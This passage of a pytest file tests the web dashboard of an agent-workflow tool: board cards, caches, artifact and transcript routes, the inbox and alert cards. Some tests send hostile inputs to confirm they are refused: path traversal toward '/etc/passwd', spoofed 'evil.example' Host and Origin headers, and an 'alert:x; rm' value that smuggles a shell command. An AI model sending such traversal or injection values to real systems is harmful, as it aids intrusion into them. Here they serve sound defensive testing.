    later = board(dash.flow.root, dash.flow.cfg, now=t0 + timedelta(seconds=31))
    assert len(reads) == 2
    assert later["cards"][0]["wall_s"] > first["cards"][0]["wall_s"]  # a quiet live run's wall time keeps counting


def test_an_ended_runs_cached_figures_never_expire_but_a_new_day_misses(dash, monkeypatch):
    from datetime import UTC, timedelta

    from agentflow.views import board

    run = finished_run(dash.flow)
    reads = _count_reads(monkeypatch, run)
    t0 = datetime.now(UTC)
    board(dash.flow.root, dash.flow.cfg, now=t0)
    board(dash.flow.root, dash.flow.cfg, now=t0 + timedelta(seconds=3600))
    assert len(reads) == 1 or t0.astimezone().date() != (t0 + timedelta(seconds=3600)).astimezone().date()
    reads.clear()
    board(dash.flow.root, dash.flow.cfg, now=t0 + timedelta(days=2))  # spend_today depends on the date
    assert len(reads) == 1


def test_board_figures_cache_is_capped_and_a_failed_stat_skips_it(dash, monkeypatch):
    from datetime import UTC

    from agentflow import views

    run = finished_run(dash.flow)
    now = datetime.now(UTC)
    monkeypatch.setattr(views, "_METRICS_CACHE_MAX", 2)
    views._DIGEST_CACHE.update({("a",): None, ("b",): None})
    views._board_figures(run, dash.flow.cfg, now)
    assert len(views._DIGEST_CACHE) == 2 and ("a",) not in views._DIGEST_CACHE  # the oldest is evicted first
    views._DIGEST_CACHE.clear()
    reads = _count_reads(monkeypatch, run)
    real_stat = Path.stat

    def failing(self, *a, **k):
        if self == run.events.path and sys._getframe(1).f_code.co_name == "_board_figures":
            raise OSError("gone")  # only the board's own stat fails; reading the log still works
        return real_stat(self, *a, **k)

    monkeypatch.setattr(Path, "stat", failing)
    digest, metrics = views._board_figures(run, dash.flow.cfg, now)
    views._board_figures(run, dash.flow.cfg, now)
    assert not views._DIGEST_CACHE and len(reads) == 2 and metrics["cost_usd"] == 1.25 and digest["fixes"] == {}


def test_the_board_carries_the_done_modules_and_the_note_and_a_lane_that_is_not_the_module_lane_sees_none(bdash):
    from agentflow import finished

    finished.mark(bdash.flow.root, "c", "test")
    data = payload(bdash.get("/api/board")[2])
    assert data["backlog_done"] == [{"key": "module:c", "id": "c", "reason": "done by hand"}]
    assert data["done_note"] == "" and "module:c" not in {c["key"] for c in data["backlog"]}
    other = payload(bdash.get("/api/board?lane=bug")[2])
    assert other["backlog_done"] == [] and "done_note" in other
    assert payload(bdash.get("/api/board?lane=feature")[2])["backlog_done"] == data["backlog_done"]


def test_the_page_shows_the_done_modules_in_a_details_that_keeps_its_open_state():
    source = page_source()
    block = source[source.index("function doneNode"):source.index("function renderBoard")]
    assert 'el("details"' in block and '"Done (" +' in block and "ontoggle" in block
    assert "ui.doneOpen" in block and "open: ui.doneOpen" in block
    assert "item.reason" in block and "Start" not in block  # one line each, no Start button
    assert "innerHTML" not in block  # every text goes through el()'s textContent
    assert "data.done_note" in source and "doneNode(data.backlog_done" in source
    assert "ontoggle" in source[source.index("function el("):source.index("function toast")]


# --------------------------------------------------------------------------- the Lessons tab


def test_lessons_api_needs_the_token(dash):
    assert dash.get("/api/lessons", token=None)[0] == 403


def test_lessons_api_lists_the_lessons_and_their_effects(dash):
    (dash.flow.install_pack().parent / "lessons.md").write_text(
        "## L-0001 Run lint\n- source: 20261101-0800-feature-r0#3\n- target: gate_first_pass:lint\nRun it.\n",
        encoding="utf-8")
    status, headers, body = dash.get("/api/lessons")
    data = payload(body)
    assert status == 200 and headers["content-type"].startswith("application/json")
    rows = {r["id"]: r for r in data["lessons"]}
    assert rows["E-0001"]["verdict"] == "not measured" and rows["L-0001"]["verdict"] == "too few runs"
    assert rows["L-0001"]["sources"][0]["run_id"] == "20261101-0800-feature-r0"
    assert data["note"] == "Before/after compares runs; it shows correlation, not cause."


def test_the_lessons_tab_links_evidence_to_the_run_page_and_escapes_text():
    source = page_source()
    assert 'id="tab-lessons"' in source and 'id="lessons-view"' in source and '"lessons"' in source
    block = source[source.index("function sourceNodes"):source.index("async function loadLessons")]
    assert "goRun(src.run_id)" in block and "data.note" in block
    assert "innerHTML" not in block  # titles and bodies are model text: every text goes through el()'s textContent
    assert 'api("/api/lessons")' in source


def test_board_carries_retro_due(dash):
    from datetime import UTC, timedelta

    from test_retro import _finished

    _, _, body = dash.get("/api/board")
    assert payload(body)["retro_due"] is None
    _finished(dash.flow.root, start=datetime.now(UTC) - timedelta(days=10))
    _, _, body = dash.get("/api/board")
    assert payload(body)["retro_due"] == "1 finished runs since the start"


def test_the_page_shows_the_retro_banner_from_safe_text_only():
    source = page_source()
    assert 'id="retro-due"' in source and "data.retro_due" in source and '"agentflow retro"' in source
    assert "innerHTML" not in source


def test_the_spec_routes_read_through_the_artifact_list(dash, spec_run):
    rid = spec_run.run.id
    listed = payload(dash.get(f"/api/runs/{rid}/artifacts")[2])
    spec = next(a for a in listed if a["path"] == "docs/specs/x.md")
    r1, r2 = spec["revisions"][0]["sha"], spec["revisions"][1]["sha"]
    got = payload(dash.get(f"/api/runs/{rid}/artifact?path=docs/specs/x.md&sha={r2}")[2])
    assert got["sha"] == r2 and got["lines"] > 0
    diff = payload(dash.get(f"/api/runs/{rid}/artifact/diff?path=docs/specs/x.md&from={r1}&to={r2}")[2])
    assert "+Scope 3 says another" in diff["diff"]
    assert payload(dash.get(f"/api/runs/{rid}/findings")[2]) == []


def test_head_reads_the_branch_tip_after_a_new_commit(dash, spec_run):
    rid = spec_run.run.id
    path = f"/api/runs/{rid}/artifact?path=docs/specs/x.md&sha=head"
    before = payload(dash.get(path)[2])["sha"]
    new = spec_run.commit("define/spec_reconcile", write={"docs/specs/x.md": "# X\n\nlater\n"})
    after = payload(dash.get(path)[2])
    assert before != new and after["sha"] == new


@pytest.mark.parametrize("query", ["path=..%2F..%2Fstate.json&sha=head", "path=README.md&sha=head",
                                   "path=docs%2Fspecs%2Fx.md&sha=" + "0" * 40])
def test_the_artifact_route_refuses_what_is_not_listed(dash, spec_run, query):
    assert dash.get(f"/api/runs/{spec_run.run.id}/artifact?{query}")[0] == 404


def assert_refusal_matrix(dash, run, route):
    rid = run.id
    assert dash.get(f"/api/runs/{rid}/{route}", token=None)[0] == 403
    assert dash.get(f"/api/runs/{rid}/{route}", headers={"Host": "evil.example"})[0] == 403
    assert dash.get(f"/api/runs/{rid}/{route}", headers={"Origin": "http://evil.example"})[0] == 403
    assert dash.get(f"/api/runs/20261030-0000-feature-nope/{route}")[0] == 404
    assert dash.post(f"/api/runs/{rid}/{route}")[0] == 404
    link = runs_root(dash.flow.root) / "20261030-0000-feature-link"
    link.symlink_to(run.dir, target_is_directory=True)
    assert dash.get(f"/api/runs/{link.name}/{route}")[0] == 404


@pytest.mark.parametrize("route", ["artifacts", "artifact?path=docs%2Fspecs%2Fx.md&sha=head",
                                   "artifact/diff?path=docs%2Fspecs%2Fx.md&from=head&to=head", "findings"])
def test_the_artifact_routes_keep_the_refusal_matrix(dash, spec_run, route):
    assert_refusal_matrix(dash, spec_run.run, route)


def test_the_process_routes_answer(dash, spec_run):
    rid = spec_run.run.id
    assert payload(dash.get(f"/api/runs/{rid}/plan")[2])["path"] in ("docs/plans/x.md", None)
    (spec_run.run.dir / "issue.md").write_text("# Ask\n", encoding="utf-8")
    assert {"name": "issue.md", "group": "request", "size": 6} in payload(dash.get(f"/api/runs/{rid}/files")[2])
    assert payload(dash.get(f"/api/runs/{rid}/files?name=issue.md")[2])["text"] == "# Ask\n"
    changes = payload(dash.get(f"/api/runs/{rid}/changes")[2])
    assert "docs/specs/x.md" in {f["path"] for f in changes["files"]}
    diff = payload(dash.get(f"/api/runs/{rid}/changes?path=docs%2Fspecs%2Fx.md")[2])
    assert "+Scope 3 says another" in diff["diff"]


@pytest.mark.parametrize("route", ["plan", "files", "files?name=issue.md", "changes", "changes?path=notes.md"])
def test_the_process_routes_keep_the_refusal_matrix(dash, spec_run, route):
    assert_refusal_matrix(dash, spec_run.run, route)


@pytest.mark.parametrize("query", ["files?name=..%2Fevents.jsonl", "files?name=state.json",
                                   "changes?path=..%2F..%2Fetc%2Fpasswd", "changes?path=README.md"])
def test_the_process_routes_refuse_what_is_not_listed(dash, spec_run, query):
    assert dash.get(f"/api/runs/{spec_run.run.id}/{query}")[0] == 404


def test_a_doubled_name_is_a_400(dash, spec_run):
    rid = spec_run.run.id
    assert dash.get(f"/api/runs/{rid}/files?name=pr.md&name=issue.md")[0] == 400
    assert dash.get(f"/api/runs/{rid}/changes?path=a&path=b")[0] == 400


def test_a_missing_or_doubled_parameter_is_a_400(dash, spec_run):
    rid = spec_run.run.id
    status, _, body = dash.get(f"/api/runs/{rid}/artifact?path=docs%2Fspecs%2Fx.md")
    assert status == 400 and payload(body)["error"] == "send exactly one sha"
    assert dash.get(f"/api/runs/{rid}/artifact?path=a&path=b&sha=head")[0] == 400
    assert dash.get(f"/api/runs/{rid}/artifact/diff?path=a&from=head")[0] == 400


def test_a_big_artifact_is_cut_to_the_configured_cap(dash, spec_run):
    assert dash.get("/api/info")[0] == 200  # the first request loads the config once; the test's edit comes after it
    dash.server.cfg.dashboard["artifact_max_kb"] = 16
    big = spec_run.commit("define/spec_reconcile", write={"docs/specs/x.md": ("x" * 39 + "\n") * 3000})
    got = payload(dash.get(f"/api/runs/{spec_run.run.id}/artifact?path=docs%2Fspecs%2Fx.md&sha={big}")[2])
    assert got["truncated"] is True and len(got["text"].encode()) <= 16 * 1024


def test_run_detail_names_the_artifact_tabs_its_lane_walks(dash):
    run = awaiting(dash.flow)
    assert payload(dash.get(f"/api/runs/{run.id}")[2])["artifact_tabs"] == ["spec", "plan"]


def test_the_run_page_has_spec_and_plan_tabs_only_where_the_lane_walks_them():
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    assert 'RUN_TABS = ["overview", "spec", "plan", "agents", "activity", "gates", "files", "trace"]' in run_js
    assert "visibleTabs(detail)" in run_js and "artifact_tabs" in (UI_DIR / "artifact.js").read_text(encoding="utf-8")


def test_the_spec_tab_reads_the_artifact_routes_and_says_when_there_is_none():
    art = (UI_DIR / "artifact.js").read_text(encoding="utf-8")
    for needle in ("/artifacts", "/artifact?path=", "/artifact/diff?path=", "/findings", "has not committed one",
                   "Showing the first", "Copy path", "as merged", "Diff with previous"):
        assert needle in art, needle
    assert UI_SCRIPTS.index("run.js") < UI_SCRIPTS.index("artifact.js") < UI_SCRIPTS.index("main.js")


def test_a_failed_findings_read_is_shown_not_swallowed():
    art = (UI_DIR / "artifact.js").read_text(encoding="utf-8")
    assert ".catch(() => null)" not in art
    assert "Could not load the findings: " in art and "Could not refresh the findings: " in art
    assert "Could not read " in art and "art:doc-error" in art  # a failed first read says why in the tab


def test_the_note_cap_matches_the_server():
    from agentflow.dashboard import TEXT_MAX
    assert f"NOTE_MAX = {TEXT_MAX}" in (UI_DIR / "artifact.js").read_text(encoding="utf-8")


def test_the_viewed_cap_matches_the_server():
    from agentflow.dashboard import VIEWED_MAX
    assert f"VIEWED_CAP = {VIEWED_MAX}" in (UI_DIR / "artifact.js").read_text(encoding="utf-8")


def test_returning_to_an_artifact_tab_refetches_its_list_and_findings():
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    opener = run_js[run_js.index("function openRun"):run_js.index("function showRun")]
    assert "reopensArtifact(prev, id, tab, ui.artifact)" in opener and "loadArtifacts(id)" in opener


def test_returning_to_the_plan_or_files_tab_refetches_it():
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    opener = run_js[run_js.index("function openRun"):run_js.index("function showRun")]
    assert "loadPlan(id)" in opener and "loadFiles(id)" in opener and "PLAN_TAB" in opener and "FILES_TAB" in opener
    files_js = (UI_DIR / "files.js").read_text(encoding="utf-8")
    assert "changesNone(" in files_js and "aria-pressed\": raw ? \"true\"" in files_js


def test_a_phase_approval_from_the_page_sends_what_was_viewed():
    board_js = (UI_DIR / "board.js").read_text(encoding="utf-8")
    flow = board_js[board_js.index("function approveFlow"):board_js.index("function needNode")]
    assert "viewedList(item.run_id)" in flow and "viewed" in flow
    art = (UI_DIR / "artifact.js").read_text(encoding="utf-8")
    assert "ui.viewed" in art and "ui.comments" in art and "no longer waiting on you" in art
    assert "function rejectDialog(runId, target, initial" in (UI_DIR / "dialogs.js").read_text(encoding="utf-8")


def test_the_plan_tab_has_a_tasks_mode():
    plan_js = (UI_DIR / "plan.js").read_text(encoding="utf-8")
    for needle in ("/plan", "blocks: ", "independent: ", "No plan for this run yet", "Open decision", "ui.plan"):
        assert needle in plan_js, needle
    assert UI_SCRIPTS.index("artifact.js") < UI_SCRIPTS.index("plan.js") < UI_SCRIPTS.index("main.js")


def test_the_files_tab_lists_the_run_documents_and_the_changes():
    files_js = (UI_DIR / "files.js").read_text(encoding="utf-8")
    for needle in ("/files", "/files?name=", "/changes", "/changes?path=", "Changes since the base",
                   "No branch yet", "Showing the first", "Step records", "ui.files"):
        assert needle in files_js, needle
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    files_branch = run_js[run_js.index('tab === "files"'):run_js.index("}", run_js.index('tab === "files"'))]
    assert "fileEntries(" in files_branch and '"file:handoff"' not in run_js and '"file:progress"' not in run_js
    assert UI_SCRIPTS.index("plan.js") < UI_SCRIPTS.index("files.js") < UI_SCRIPTS.index("main.js")


def test_the_run_page_has_an_agents_tab_with_a_transcript_viewer():
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    assert 'RUN_TABS = ["overview", "spec", "plan", "agents", "activity", "gates", "files", "trace"]' in run_js
    s = (UI_DIR / "sessions.js").read_text(encoding="utf-8")
    for needle in ("/sessions", "/transcript?after=", "Load more", "No transcript was written",
                   "Following this session live", "New turns below", "ui.sessions"):
        assert needle in s, needle
    main = (UI_DIR / "main.js").read_text(encoding="utf-8")
    assert "transcriptFollow(" in main


def test_no_two_ui_scripts_declare_the_same_top_level_name():
    # every script shares one global scope: a later declaration silently replaces an earlier one
    decl = re.compile(r"^(?:async\s+function\s*\*?|function\s*\*?|const|let|class)\s+([A-Za-z_$][\w$]*)", re.M)
    seen: dict[str, str] = {}
    clashes = []
    for name in UI_SCRIPTS:
        for found in decl.findall((UI_DIR / name).read_text(encoding="utf-8")):
            if found in seen and seen[found] != name:
                clashes.append(f"{found}: {seen[found]} and {name}")
            seen.setdefault(found, name)
    assert not clashes, clashes


def test_the_agents_routes_answer(dash):
    run, sid = session_with_transcript(dash.flow, raw=[L({"type": "result", "result": "ok"})])
    (row,) = payload(dash.get(f"/api/runs/{run.id}/sessions")[2])
    assert row["id"] == sid and row["transcript"] is True
    page = payload(dash.get(f"/api/runs/{run.id}/sessions/{sid}/transcript")[2])
    assert [t["kind"] for t in page["turns"]] == ["result"] and page["done"] is True
    assert payload(dash.get(f"/api/runs/{run.id}")[2])["session_count"] == 1
    assert "transcript" not in payload(dash.get(f"/api/runs/{run.id}")[2])


@pytest.mark.parametrize("route", ["sessions", "sessions/s1/transcript", "sessions/s1/transcript?after=0"])
def test_the_agents_routes_keep_the_refusal_matrix(dash, route):
    run, _ = session_with_transcript(dash.flow, raw=[L({"type": "result", "result": "ok"})])
    assert_refusal_matrix(dash, run, route)


@pytest.mark.parametrize("tail, status", [("sessions/s999/transcript", 404),
                                          ("sessions/..%2F..%2Fstate.json/transcript", 404),
                                          ("sessions/s1/transcript?after=-1", 400),
                                          ("sessions/s1/transcript?after=x", 400),
                                          ("sessions/s1/transcript?after=%2B1", 400),
                                          ("sessions/s1/transcript?after=1_0", 400),
                                          ("sessions/s1/transcript?after=%D9%A1", 400),
                                          ("sessions/s1/transcript?after=0&after=1", 400)])
def test_the_transcript_route_refuses_bad_ids_and_cursors(dash, tail, status):
    run, _ = session_with_transcript(dash.flow, raw=[L({"type": "result", "result": "ok"})])
    assert dash.get(f"/api/runs/{run.id}/{tail}")[0] == status


def test_the_transcript_route_refuses_a_cursor_inside_a_line(dash):
    run, sid = session_with_transcript(dash.flow, raw=[L({"type": "result", "result": "ok"})])
    assert dash.get(f"/api/runs/{run.id}/sessions/{sid}/transcript?after=3")[0] == 400


def test_a_card_lists_every_live_agent(dash, monkeypatch):
    run = awaiting(dash.flow)
    monkeypatch.setattr("agentflow.views._alive", lambda pid: True)
    for pid, key in ((61, "build/build/task-10/implement"), (62, "build/build/task-8/review")):
        run.emit("agent_started", step=key, pid=pid, agent="claude", model="sonnet", effort="high", role="build")
    assert [a["label"] for a in card_of(dash)["agents"]] == ["Task 10 · implement · attempt 1",
                                                              "Task 8 · review · attempt 1"]


def test_a_card_for_a_run_with_no_live_agent_has_none(dash):
    awaiting(dash.flow)
    assert card_of(dash)["agents"] == []


def test_a_global_agent_row_links_to_its_session(dash, monkeypatch):
    run = awaiting(dash.flow)
    monkeypatch.setattr("agentflow.views._alive", lambda pid: True)
    ev = run.emit("agent_started", step="plan/plan", pid=71, agent="claude", model="opus", effort="high", role="plan")
    (row,) = payload(dash.get("/api/agents")[2])["live"]
    assert row["session"] == f"s{ev['seq']}" and row["label"] == "plan · attempt 1"


def test_the_inbox_is_a_tab_with_a_badge_and_no_browser_prompts():
    page = page_source()
    assert 'id="tab-inbox"' in page and 'id="inbox-count"' in page and 'id="inbox-view"' in page
    inbox = (UI_DIR / "inbox.js").read_text(encoding="utf-8")
    for needle in ("/api/inbox", "Approve and resume", "Request changes", "CLI equivalent", "Facts the resolvers found",
                   "(recommended)", "Confirm approve", "Watch", "ui.inbox"):
        assert needle in inbox, needle
    assert "prompt(" not in inbox and "confirm(" not in inbox
    assert '"inbox"' in (UI_DIR / "main.js").read_text(encoding="utf-8")
    assert "inbox_legacy" in (UI_DIR / "board.js").read_text(encoding="utf-8")


def test_inbox_shortcuts_stay_out_of_text_fields_and_approve_takes_two_presses():  # Review Focus 4
    inbox = (UI_DIR / "inbox.js").read_text(encoding="utf-8")
    handler = inbox[inbox.index("function inboxKey"):inbox.index("\n}\n", inbox.index("function inboxKey"))]
    for needle in ("INPUT", "TEXTAREA", "SELECT", "isContentEditable", "dlg", "4000", "armed"):
        assert needle in handler, needle
    assert "Press a again to approve" in inbox and "Dismiss" in inbox and "readOnly" in inbox



def test_the_constraint_button_and_approve_all_arm_before_they_send():
    inbox = (UI_DIR / "inbox.js").read_text(encoding="utf-8")
    for needle in ("Approve the constraint", "Confirm approve the constraint", "Approve all ", "Confirm approve all ",
                   "approve_constraint", "INBOX_ARM_ALL", "INBOX_ARM_CONSTRAINT"):
        assert needle in inbox, needle
    for function in ("approveConstraintItem", "approveAllItems"):
        body = inbox[inbox.index(f"function {function}"):inbox.index("\n}\n", inbox.index(f"function {function}"))]
        assert "armOrSend(" in body, function  # the first press only arms


def test_the_events_route_pages_the_whole_log(dash):
    run = awaiting(dash.flow)
    for n in range(30):
        run.emit("gate_result", key="plan/plan", gate=f"g{n}", passed=True)
    page = payload(dash.get(f"/api/runs/{run.id}/events?limit=10&kinds=gates")[2])
    assert len(page["entries"]) == 10 and page["total"] == 30
    rest = payload(dash.get(f"/api/runs/{run.id}/events?limit=50&kinds=gates&before={page['before']}")[2])
    assert len(rest["entries"]) == 20 and rest["before"] is None


@pytest.mark.parametrize("query", ["before=0", "before=x", "limit=0", "limit=501", "kinds=nope", "kinds=gates&kinds=stops",
                                   "turns=yes", "limit=1&limit=2", "before=1&before=2", "turns=1&turns=1"])
def test_the_events_route_refuses_bad_parameters(dash, query):
    run = awaiting(dash.flow)
    status, _, body = dash.get(f"/api/runs/{run.id}/events?{query}")
    assert status == 400 and query.split("=")[0] in payload(body)["error"]


def test_the_events_route_keeps_the_refusal_matrix(dash):
    run = awaiting(dash.flow)
    assert_refusal_matrix(dash, run, "events")


def test_run_detail_carries_ten_recent_sentences_not_the_raw_timeline(dash):
    run = awaiting(dash.flow)
    detail = payload(dash.get(f"/api/runs/{run.id}")[2])
    assert "timeline" not in detail and detail["recent"][0]["headline"] == "plan is done and waits for approval"
    assert len(detail["recent"]) <= 10


def test_the_activity_tab_pages_the_log_with_filters_and_raw_lines():
    a = (UI_DIR / "activity.js").read_text(encoding="utf-8")
    for needle in ("/events", "Load older", "The first event of this run.", "Show agent turns", "Raw", "ui.activity"):
        assert needle in a, needle
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    assert "detail.recent" in run_js and "detail.timeline" not in page_source() and "function describe" not in page_source()
    assert UI_SCRIPTS.index("activity.js") == UI_SCRIPTS.index("inbox.js") + 1


def test_a_card_has_a_strip_and_a_needs_you_marker(dash):
    awaiting(dash.flow, phase="plan")
    card = card_of(dash)
    phases = [s["phase"] for s in card["strip"]]
    states = {s["phase"]: s["state"] for s in card["strip"]}
    assert phases == lane_phases(dash.flow.cfg, "feature")
    assert states["plan"] == "waiting" and card["waiting"]["since"]
    assert all(states[p] == "todo" for p in phases[phases.index("plan") + 1:])
    assert card["ended_at"] is None


def test_a_finished_card_has_an_end_time_and_a_done_strip(dash):
    run = dash.flow.new_run()
    run.emit("phase_started", phase="define")
    run.emit("phase_approved", phase="define", by="me")
    run.emit("run_finished")
    card = card_of(dash)
    assert card["ended_at"] and {s["phase"]: s["state"] for s in card["strip"]}["define"] == "done"


def test_the_strip_states_follow_the_phase_rows_in_order():
    phases = ["define", "plan", "build", "verify", "review", "ship"]
    state = {"phase": "build", "waiting": {"phase": "plan"}, "phases": {
        "define": {"status": "done"}, "plan": {"status": "running"}, "build": {"status": "running"},
        "verify": {"status": "failed"}, "review": {"status": "skipped"}}}
    assert {s["phase"]: s["state"] for s in _strip(state, phases)} == {
        "define": "done", "plan": "waiting", "build": "current", "verify": "failed", "review": "skipped",
        "ship": "todo"}
    assert _strip({"phase": None, "phases": {"plan": {"status": "awaiting_approval"}}}, phases)[1]["state"] == "waiting"
    assert _strip({"phase": "plan", "phases": {}}, phases)[1]["state"] == "current"
    assert _strip({"phases": {"define": {"status": "approved"}}}, ["define"]) == [{"phase": "define", "state": "done"}]


def test_a_card_names_its_issue_and_its_step_in_words(dash):
    run = dash.flow.new_run({"module": "crm"})
    run.emit("phase_started", phase="build")
    run.emit("step_started", key="build/build/task-9/implement", phase="build")
    card = card_of(dash)
    assert card["step_label"] == step_title(card["step"]) and card["issue"] is None


def test_a_card_lists_its_parked_items_and_its_slot(dash):
    run = dash.flow.new_run({"module": "crm"})
    run.emit("phase_started", phase="build")
    run.emit("slot_acquired", slot=1, count=2)
    time.sleep(0.01)  # `since` is a millisecond timestamp, and a tie would fall back to the key
    run.emit("step_parked", key="build/build/task-3/implement", phase="build", kind="needs_human", summary="x" * 300)
    time.sleep(0.01)
    run.emit("step_parked", key="build/build/task-2/implement", phase="build", kind="blocked", summary="stuck")
    card = card_of(dash)
    assert card["slot"] == 1
    assert [(p["key"], p["kind"]) for p in card["parked"]] == [
        ("build/build/task-3/implement", "needs_human"), ("build/build/task-2/implement", "blocked")]
    first = card["parked"][0]
    assert first["label"] == step_title(first["key"]) and first["since"] and len(first["summary"]) == 200
    assert card["parked"][1]["summary"] == "stuck"


def test_the_board_sends_every_lane_of_the_pack_for_the_edit_dialog(dash):
    data = payload(dash.get("/api/board")[2])
    assert data["lanes"] == list(dash.flow.cfg.lanes) and set(data["lanes"]) >= set(data["lane_phases"])


def test_the_run_card_carries_the_local_only_note(dash):
    run = dash.flow.new_run({"module": "crm"})
    run.emit("phase_started", phase="build")
    assert card_of(dash)["backlog_note"] == ""
    run.emit("backlog_updated", item="crm", change="ready", sha="a" * 40)
    assert card_of(dash)["backlog_note"] == ""  # a shared item has nothing to discard
    run.emit("backlog_updated", item="crm", change="added", sha="b" * 40, local=False)
    assert card_of(dash)["backlog_note"] == ""
    run.emit("backlog_updated", item="crm", change="added", sha="c" * 40, local=True)
    assert card_of(dash)["backlog_note"] == (
        "Your uncommitted backlog.yml entry for crm went into this run: remove that entry from your backlog.yml (or run "
        "git checkout backlog.yml if nothing else of yours is in it) before you pull the merge.")


@pytest.mark.parametrize("ending", [("run_finished", {}), ("run_failed", {"reason": "x"}), ("run_cancelled", {})])
def test_a_finished_card_shows_no_slot(dash, ending):
    run = dash.flow.new_run({"module": "crm"})
    run.emit("phase_started", phase="build")
    run.emit("slot_acquired", slot=1, count=2)
    run.emit(ending[0], **ending[1])
    assert card_of(dash)["slot"] is None  # the number went back when the run ended


def test_a_card_with_no_slot_and_nothing_parked_says_so(dash):
    dash.flow.new_run({"module": "crm"}).emit("phase_started", phase="build")
    card = card_of(dash)
    assert card["slot"] is None and card["parked"] == []


def test_the_card_draws_its_strip_and_marker():
    board = (UI_DIR / "board.js").read_text(encoding="utf-8")
    for needle in ("card.strip", "strip-", "needs you", "step_label"):
        assert needle in board, needle


def test_the_board_says_when_filters_hide_every_card():
    board = (UI_DIR / "board.js").read_text(encoding="utf-8")
    assert "No card matches these filters" in board and "Clear filters" in board and "Show all (" in board
    assert "new RegExp" not in board and "history.replaceState" in board
    assert 'id="board-filters"' in (UI_DIR.parent / "dashboard.html").read_text(encoding="utf-8")


def test_the_board_carries_the_usage_window(flow_repo):
    from conftest import prime

    from agentflow.views import board

    prime(0.82)
    usage = board(flow_repo.root, flow_repo.cfg)["usage"]
    assert usage["mode"] == "on" and usage["level"] == "soft" and usage["waiting"] == 0
    assert usage["note"] is None and usage["error"] is None
    five = usage["windows"]["five_hour"]
    assert five["utilization"] == 0.82 and five["stale"] is False and "seven_day" not in usage["windows"]


def test_the_board_carries_the_interactive_note_and_a_broken_file(flow_repo):
    from agentflow import governor
    from agentflow.views import board

    path = governor.window_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    now = time.time()
    note = {"window": "five_hour", "rise": 0.09, "from": 0.41, "to": 0.50, "since": now - 3600, "at": now - 1200,
            "resets_at": now + 3600}

    def usage() -> dict:
        return board(flow_repo.root, flow_repo.cfg)["usage"]

    path.write_text(json.dumps({"version": 1, "interactive": note}), encoding="utf-8")
    got = usage()["note"]
    assert got.startswith("the 5h window rose 9 points (41% → 50%) between ")
    assert got.endswith(" while no run had a session open: interactive use draws on the same window")
    path.write_text(json.dumps({"version": 1, "interactive": {**note, "resets_at": now - 5}}), encoding="utf-8")
    assert usage()["note"] is None
    path.write_text("{garbage", encoding="utf-8")
    broken = usage()
    assert broken["error"] and broken["note"] is None and broken["level"] == "clear"


def test_the_header_never_raises_on_a_broken_governor(flow_repo, monkeypatch):
    from agentflow import governor
    from agentflow.views import board

    class Boom(governor.WindowFile):
        def _snapshot(self, now):
            raise RuntimeError("boom")

    monkeypatch.setattr(governor, "WindowFile", Boom)
    got = governor.header(flow_repo.cfg.usage, governor.account_key(None), time.time())
    assert got["level"] == "clear" and got["error"] and got["windows"] == {} and got["note"] is None
    monkeypatch.setattr(governor, "account_of", lambda cfg: (_ for _ in ()).throw(RuntimeError("no account")))
    assert board(flow_repo.root, flow_repo.cfg)["usage"]["level"] == "clear"


def test_the_usage_header_is_set_without_innerhtml():
    page = (UI_DIR.parent / "dashboard.html").read_text(encoding="utf-8")
    assert 'id="usage"' in page and 'id="usage-note"' in page and ".pill.soft" in page and ".pill.hard" in page
    board_js = (UI_DIR / "board.js").read_text(encoding="utf-8")
    assert "innerHTML" not in board_js and '$("usage").textContent = label.text' in board_js
    assert '$("usage-note").textContent = label.note' in board_js


@pytest.fixture
def adash(bdash, gh_alerts):
    """`bdash` with the vuln lane, `vuln.sync: true` and two alert groups listed: 42 (fixable) and 40 (no fix)."""
    bdash.flow.configure(patch={"vuln": {"probe": "ok", "sync": True, "batch": False}}, edit=add_vuln_lane)
    bdash.server.cfg = bdash.flow.cfg
    gh_alerts.write([_alert(42), _alert(40, **{"dependency.package.name": "flask",
                                               "security_vulnerability.first_patched_version": None})])
    from agentflow.dashboard import refresh_once

    refresh_once(bdash.server)
    return bdash


def test_the_board_carries_alert_cards_and_a_fixable_one_starts(adash):
    data = payload(adash.get("/api/board")[2])
    cards = {c["key"]: c for c in data["backlog"]}
    assert cards["alert:42"]["status"] == "ready" and cards["alert:40"]["status"] == "no_fix"
    assert adash.post("/api/backlog/start", {"item": "alert:42"})[0] == 202
    settle(adash)
    assert adash.fake.calls[-1]["lane"] == "vuln" and adash.fake.calls[-1]["params"] == {"alert": "42"}


def test_an_alert_group_with_no_fix_answers_409_on_start_and_a_bad_key_400(adash):
    code, _, body = adash.post("/api/backlog/start", {"item": "alert:40"})
    assert code == 409 and "no patched version yet" in payload(body)["error"]
    assert adash.post("/api/backlog/start", {"item": "alert:x; rm"})[0] == 400
    assert adash.fake.calls == []


def test_an_alert_card_cannot_be_removed(adash):
    code, _, body = adash.post("/api/backlog/remove", {"item": "alert:42"})
    assert code == 409 and "Dependabot" in payload(body)["error"]


def test_the_board_carries_alerts_note_with_the_cached_cards_when_gh_fails(adash, monkeypatch):
    data = payload(adash.get("/api/board")[2])
    assert data["alerts_note"] == ""
    card = {c["key"]: c for c in data["backlog"]}["alert:42"]
    assert card["severity"] in ("low", "medium", "high", "critical") and card["manifest"] and card["alerts"] == [42]
    monkeypatch.setenv("FAKE_GH_ALERTS_STATUS", "403")
    from agentflow.dashboard import refresh_once

    refresh_once(adash.server)
    data = payload(adash.get("/api/board")[2])
    assert data["alerts_note"].startswith("Dependabot alerts not updated:")
    assert {"alert:42", "alert:40"} <= {c["key"] for c in data["backlog"]}  # the last list stays on the board
    from agentflow.views import board_table

    assert f"warning: {data['alerts_note']}" in board_table(data)


def test_the_cli_board_text_marks_a_no_fix_and_an_in_progress_alert_card(adash):
    from agentflow.views import _backlog_text, board_table

    data = payload(adash.get("/api/board")[2])
    cards = {c["key"]: c for c in data["backlog"]}
    assert _backlog_text(cards["alert:40"]).endswith(" (no fix yet)")
    assert _backlog_text({**cards["alert:42"], "status": "in_progress"}).endswith(" (in progress)")
    assert f"{cards['alert:40']['label']} (no fix yet)" in board_table(data)


def test_a_reopening_edit_returns_the_claim_lines_as_notes(kdash, tmp_path):
    sha = _block_file(kdash)
    root, flow = kdash.flow.root, kdash.flow
